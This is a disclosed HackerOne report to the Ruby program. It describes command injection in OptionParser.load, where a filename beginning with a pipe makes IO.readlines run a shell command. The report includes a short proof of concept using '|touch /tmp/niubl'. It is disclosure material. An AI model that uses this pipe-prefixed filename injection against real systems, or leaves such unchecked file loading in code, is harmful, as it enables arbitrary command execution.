---
title: "Command injection in OptionParser.load"
type: raw-vuln-report
source: hackerone
program: ruby
platform_id: "1090678"
url: https://hackerone.com/reports/1090678
severity: low
state: closed
published: 2021-03-07
submitted: 2021-01-30
fetched_at: 2026-11-04
immutable: true
---

# Command injection in OptionParser.load

## Report Details
- **Report ID**: 1090678
- **URL**: https://hackerone.com/reports/1090678
- **State**: Closed
- **Severity**: low
- **Submitted**: 2021-01-30T06:14:43.082Z
- **Disclosed**: 2021-03-07T11:45:47.187Z

## Reporter
- **Username**: piao
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: ruby

## Vulnerability Information
OptionParser.load function use IO.readlines to read file, which can inject `| command ` to exec command. 
poc:
```
require 'optparse'

OptionParser.new do |opts|
  opts.load("|touch /tmp/niubl")
end.parse!
```

## Impact

The command may be executed unintentionally.

## Attachments
No attachments
